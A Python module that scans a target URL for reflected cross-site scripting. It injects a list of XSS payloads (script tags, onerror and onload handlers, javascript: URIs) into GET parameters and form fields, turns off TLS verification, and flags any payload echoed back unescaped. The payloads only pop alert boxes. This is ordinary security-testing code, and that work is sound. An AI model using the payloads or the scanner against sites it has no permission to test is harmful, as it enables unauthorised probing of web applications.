import requests
import urllib3
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from bs4 import BeautifulSoup

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

XSS_PAYLOADS = [
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert(1)>",
    "'\"><script>alert(1)</script>",
    "<svg onload=alert(1)>",
    "<body onload=alert(1)>",
    "<iframe src=javascript:alert(1)>",
    "<input autofocus onfocus=alert(1)>",
    "javascript:alert(1)",
    "';alert(1)//",
    "<ScRiPt>alert(1)</ScRiPt>",
    "<img src=\"x\" onerror=\"alert(1)\">",
    "\"><img src=x onerror=alert(1)>",
    "'><svg onload=alert(1)>",
    "<details open ontoggle=alert(1)>",
]

DOM_PAYLOADS = [
    "#<script>alert(1)</script>",
    "#<img src=x onerror=alert(1)>",
    "#javascript:alert(1)",
]

HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "Accept": "text/html,application/xhtml+xml,*/*;q=0.8",
}

def build_session(cookies=None):
    session = requests.Session()
    session.headers.update(HEADERS)
    session.verify = False
    if cookies:
        for c in cookies.split(";"):
            c = c.strip()
            if "=" in c:
                k, v = c.split("=", 1)
                session.cookies.set(k.strip(), v.strip())
    return session

def inject_get(url, param, payload):
    parsed = urlparse(url)
    params = parse_qs(parsed.query, keep_blank_values=True)
    params[param] = [payload]
    new_query = urlencode(params, doseq=True)
    return urlunparse(parsed._replace(query=new_query))

def extract_forms(url, session):
    try:
        r = session.get(url, timeout=10)
        soup = BeautifulSoup(r.text, "html.parser")
        forms = []
        for form in soup.find_all("form"):
            action = form.get("action", url)
            method = form.get("method", "get").lower()
            if action and not action.startswith("http"):
                parsed = urlparse(url)
                action = f"{parsed.scheme}://{parsed.netloc}{action}"
            inputs = {}
            for inp in form.find_all(["input", "textarea"]):
                name = inp.get("name", "")
                val  = inp.get("value", "test")
                if name and inp.get("type", "text") not in ["submit", "hidden", "button"]:
                    inputs[name] = val or "test"
            if inputs:
                forms.append({"action": action, "method": method, "inputs": inputs})
        return forms
    except Exception:
        return []

def check_xss(url, timeout=10, cookies=None):
    results = []
    session = build_session(cookies)

    # connectivity check
    try:
        orig = session.get(url, timeout=timeout)
        original_body = orig.text.lower()
    except requests.exceptions.ConnectionError as e:
        return [{"type": "XSS", "status": "CONNECTION ERROR",
                 "detail": f"Cannot reach target: {str(e)[:120]}", "severity": "INFO"}]
    except Exception as e:
        return [{"type": "XSS", "status": "ERROR",
                 "detail": str(e)[:120], "severity": "INFO"}]

    found_vuln = False
    parsed = urlparse(url)
    get_params = parse_qs(parsed.query, keep_blank_values=True)

    # ── 1. GET parameter reflected XSS ──────────────────────────────────────────
    for param in get_params:
        for payload in XSS_PAYLOADS:
            try:
                test_url = inject_get(url, param, payload)
                resp = session.get(test_url, timeout=timeout)

                if payload in resp.text:
                    results.append({
                        "type": "Cross-Site Scripting (XSS)",
                        "status": "VULNERABLE — Reflected",
                        "method": "GET",
                        "parameter": param,
                        "payload": payload,
                        "detail": "Payload reflected unescaped in response",
                        "severity": "HIGH",
                        "url": test_url
                    })
                    found_vuln = True
                    break
            except requests.exceptions.RequestException:
                continue
        if found_vuln:
            break

    # ── 2. POST form XSS ─────────────────────────────────────────────────────────
    if not found_vuln:
        forms = extract_forms(url, session)
        for form in forms:
            for field in form["inputs"]:
                for payload in XSS_PAYLOADS[:6]:
                    try:
                        data = dict(form["inputs"])
                        data[field] = payload
                        if form["method"] == "post":
                            resp = session.post(form["action"], data=data, timeout=timeout)
                        else:
                            resp = session.get(form["action"], params=data, timeout=timeout)

                        if payload in resp.text:
                            results.append({
                                "type": "Cross-Site Scripting (XSS)",
                                "status": "VULNERABLE — Reflected (POST)",
                                "method": "POST",
                                "parameter": field,
                                "payload": payload,
                                "detail": "Payload reflected in POST form response",
                                "severity": "HIGH",
                                "url": form["action"]
                            })
                            found_vuln = True
                            break
                    except requests.exceptions.RequestException:
                        continue
                if found_vuln:
                    break
            if found_vuln:
                break

    # ── 3. DOM-based XSS check (hash fragment) ───────────────────────────────────
    if not found_vuln:
        results.append({
            "type": "XSS — DOM Based",
            "status": "MANUAL CHECK NEEDED",
            "detail": f"Test these in browser: {url}#<script>alert(1)</script>",
            "severity": "INFO"
        })

    if not any(r["status"].startswith("VULNERABLE") for r in results):
        results.insert(0, {
            "type": "Cross-Site Scripting (XSS)",
            "status": "NOT DETECTED",
            "detail": f"Tested {len(get_params)} GET param(s) + {len(extract_forms(url, session))} POST form(s)",
            "severity": "LOW"
        })

    return results